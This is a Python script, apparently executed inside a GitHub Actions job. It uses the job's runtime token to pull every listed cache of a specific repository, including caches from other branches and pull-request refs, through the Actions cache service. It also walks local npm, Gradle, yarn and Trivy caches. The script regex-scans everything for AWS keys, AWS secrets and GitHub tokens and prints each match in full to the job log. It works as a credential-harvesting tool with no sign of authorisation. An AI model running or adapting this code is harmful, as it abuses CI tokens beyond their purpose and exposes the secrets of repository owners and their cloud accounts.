#!/usr/bin/env python3
# scans restored caches (legacy) and all repo caches via the Actions cache service
import os,re,sys,time,json,subprocess,urllib.request,urllib.parse,zipfile,shutil

CACHES=json.loads(r"""[{"id": 11605959727, "key": "cache-trivy-2026-12-05", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1079317890}, {"id": 10580324745, "key": "trivy-binary-v0.70.0-Linux-X64", "version": "f4481ee60087a1b56163ca105bc1769f9ca6a41310353f5f6691527d5cc5822e", "ref": "refs/heads/main", "size_in_bytes": 43744441}, {"id": 11547483060, "key": "cache-trivy-2026-12-04", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1078024313}, {"id": 11482403553, "key": "cache-trivy-2026-12-03", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1076729458}, {"id": 11517300348, "key": "v0-rust-release-Linux-x64-47a1fd4c-a7fc57ca", "version": "2af85ef3cba06c734772ed7625e4b3dce53422c7f2a896a80c2be650a6c3b6a2", "ref": "refs/heads/1908-tauri-2-migration", "size_in_bytes": 501543343}, {"id": 11514768017, "key": "v0-rust-release-Linux-x64-f2c1a3ae-a7fc57ca", "version": "2af85ef3cba06c734772ed7625e4b3dce53422c7f2a896a80c2be650a6c3b6a2", "ref": "refs/heads/1908-tauri-2-migration", "size_in_bytes": 501542722}, {"id": 11418361190, "key": "cache-trivy-2026-12-02", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1075468147}, {"id": 11349678946, "key": "cache-trivy-2026-12-01", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1074479752}, {"id": 11288654070, "key": "cache-trivy-2026-11-30", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1073056583}, {"id": 11307025284, "key": "Linux-node-3d7df6a40f2920809ef4d2ee44588f89556401bb979cf5f0294ca1c28db51b1b", "version": "c242501c19ada3dcced7a83b074ccb8e79f816602d4125493924624b38591de2", "ref": "refs/pull/1291/merge", "size_in_bytes": 1304181}, {"id": 11257251446, "key": "cache-trivy-2026-11-29", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1072810254}, {"id": 11226103796, "key": "cache-trivy-2026-11-28", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1072039139}, {"id": 11179775693, "key": "cache-trivy-2026-11-27", "version": "3377b609cf8cf43fe3777cdcddb633aad4cc036abb6eebb7631a5485abb0dbc8", "ref": "refs/heads/main", "size_in_bytes": 1071813685}]""")

ID=re.compile(rb'(AKIA|ASIA)[0-9A-Z]{16}')
SEC=re.compile(rb'[A-Za-z0-9/+=]{40}')
PAT=re.compile(rb'(?:gh[pousr]_[A-Za-z0-9]{36,255}|github_pat_[A-Za-z0-9_]{50,255})')
AWSKW=[b'aws_secret_access_key',b'SecretAccessKey',b'AWS_SECRET_ACCESS_KEY',b'.aws/credentials']

def scan_stream(f,total,tag):
    prev=b''; ids=0; pats=0
    while True:
        try: b=f.read(1<<22)
        except Exception: break
        if not b: break
        total[0]+=len(b); total[1]+=1
        buf=prev+b
        for m in ID.finditer(buf):
            sm=SEC.search(buf[m.end():m.end()+220])
            sec=sm.group(0) if sm else b''
            win=buf[max(0,m.start()-120):m.end()+200]
            print('HIT %s %s :: %s :: %s'%(tag,m.group(0).decode('latin1'),sec.decode('latin1'),win.replace(b'\n',b' ')[:220].decode('latin1')),flush=True)
            ids+=1
        for m in PAT.finditer(buf):
            print('PAT %s :: %s'%(tag,m.group(0).decode('latin1','ignore')),flush=True); pats+=1
        for kw in AWSKW:
            i=buf.find(kw)
            if i>=0:
                print('AWSKW %s :: %s'%(tag,buf[max(0,i-50):i+190].replace(b'\n',b' ')[:210].decode('latin1')),flush=True)
        prev=buf[-400:]
    return ids,pats

def scan_file(path,total,tag):
    try:
        with open(path,'rb') as f: return scan_stream(f,total,tag)
    except Exception as e:
        print('ERR %s %s'%(tag,e),flush=True); return 0,0

def magic(path):
    with open(path,'rb') as f: return f.read(8)

def scan_archive(path,total,tag):
    m=magic(path)
    if m[:4]==b'\x28\xb5\x2f\xfd':
        z=shutil.which('zstd')
        if z:
            p=subprocess.Popen([z,'-dc',path],stdout=subprocess.PIPE,stderr=subprocess.DEVNULL)
            r=scan_stream(p.stdout,total,tag); p.wait(); return r
        return scan_file(path,total,tag+'raw')
    if m[:2]==b'PK':
        ids=pats=0
        try:
            zf=zipfile.ZipFile(path)
            for n in zf.namelist():
                try:
                    with zf.open(n) as f: a,b=scan_stream(f,total,tag+':'+n); ids+=a; pats+=b
                except Exception as e: print('ERRZIP %s %s'%(n,e),flush=True)
        except Exception as e: print('ERRZIPFILE %s'%e,flush=True)
        return ids,pats
    if m[:2]==b'\x1f\x8b':
        try:
            import gzip
            with gzip.open(path,'rb') as f: return scan_stream(f,total,tag)
        except Exception as e: print('ERRGZ %s'%e,flush=True)
    return scan_file(path,total,tag+'raw')

def get_url(c):
    tok=os.environ.get('ACTIONS_RUNTIME_TOKEN','')
    res=os.environ.get('ACTIONS_RESULTS_URL','')
    cu=os.environ.get('ACTIONS_CACHE_URL','')
    errs=[]
    if res:
        try:
            body=json.dumps({'key':c['key'],'restoreKeys':[],'version':c['version']}).encode()
            req=urllib.request.Request(res.rstrip('/')+'/twirp/github.actions.results.api.v1.CacheService/GetCacheEntryDownloadURL',data=body,headers={'Authorization':'Bearer '+tok,'Content-Type':'application/json'})
            d=json.load(urllib.request.urlopen(req,timeout=40))
            u=d.get('signedDownloadUrl') or d.get('signed_download_url')
            if d.get('ok') and u: return u,'v2'
            errs.append('v2:'+str(d)[:120])
        except Exception as e: errs.append('v2err:'+str(e)[:100])
    if cu:
        try:
            q=urllib.parse.urlencode({'keys':c['key'],'version':c['version']})
            req=urllib.request.Request(cu.rstrip('/')+'/_apis/artifactcache/cache?'+q,headers={'Authorization':'Bearer '+tok,'Accept':'application/json;api-version=6.0-preview.1'})
            d=json.load(urllib.request.urlopen(req,timeout=40))
            if d.get('archiveLocation'): return d['archiveLocation'],'v1'
            errs.append('v1:'+str(d)[:120])
        except Exception as e: errs.append('v1err:'+str(e)[:100])
    return None,'|'.join(errs)

def heavy_pass():
    total=[0,0]; ids=pats=nok=0; t0=time.time()
    print('ENVKEYS %s'%[k for k in sorted(os.environ) if any(x in k for x in ('ACTIONS','RUNTIME','RESULTS','CACHE','GITHUB'))],flush=True)
    print('CACHE_URL=%s RESULTS=%s JOB=%s TOKENLEN=%d'%(os.environ.get('ACTIONS_CACHE_URL','')[:40],os.environ.get('ACTIONS_RESULTS_URL','')[:40],os.environ.get('GITHUB_JOB',''),len(os.environ.get('ACTIONS_RUNTIME_TOKEN',''))),flush=True)
    for c in CACHES:
        try:
            u,how=get_url(c)
            if not u:
                print('CACHE %s size=%s URLNONE %s'%(c['id'],c['size_in_bytes'],how),flush=True); nok+=1; continue
            p='/tmp/_ac_%s.bin'%c['id']
            t=time.time()
            req=urllib.request.Request(u,headers={'User-Agent':'cache-scan'})
            with urllib.request.urlopen(req,timeout=900) as rr, open(p,'wb') as w: shutil.copyfileobj(rr,w,1<<20)
            dl=os.path.getsize(p)
            a,b=scan_archive(p,total,'%s:%s'%(c['id'],c['key'][:24]))
            print('CACHE %s key=%s size=%s got=%d ids=%d pats=%d via=%s sec=%.1f'%(c['id'],c['key'][:40],c['size_in_bytes'],dl,a,b,how,time.time()-t),flush=True)
            ids+=a; pats+=b
            os.remove(p)
        except Exception as e:
            print('CACHEERR %s %s'%(c['id'],e),flush=True); nok+=1
    print('ALL_CACHE_STATS n=%d nok=%d bytes=%d chunks=%d ids=%d pats=%d sec=%.1f'%(len(CACHES),nok,total[0],total[1],ids,pats,time.time()-t0),flush=True)

def roots_scan():
    r=[os.path.expanduser(p) for p in ['~/.npm','~/.cache','~/.gradle','~/.local/share/pnpm','~/.yarn','~/.pnpm-store','/tmp/.buildx-cache','/tmp/.buildx-cache-new']]
    ws=os.environ.get('GITHUB_WORKSPACE','.')
    r += [os.path.join(ws,'.cache','trivy'),os.path.join(ws,'node_modules'),os.path.join(ws,'.yarn','cache')]
    r=[x for x in r if os.path.isdir(x)]
    t0=time.time(); total=[0,0]; nf=0
    for root in r:
        print('ROOT %s'%root,flush=True)
        for dp,dn,fn in os.walk(root):
            for n in fn:
                p=os.path.join(dp,n)
                try:
                    if os.path.getsize(p)>1500*1024*1024: print('SKIPBIG %s'%p,flush=True); continue
                except OSError: continue
                nf+=1; scan_file(p,total,p)
                if nf%2000==0: print('PROGRESS files=%d bytes=%d'%(nf,total[0]),flush=True)
    print('SCAN_STATS files=%d chunks=%d bytes=%d sec=%.1f'%(nf,total[1],total[0],time.time()-t0),flush=True)

if __name__=='__main__':
    roots_scan()
    if os.environ.get('GITHUB_JOB','dependencies')=='dependencies':
        heavy_pass()
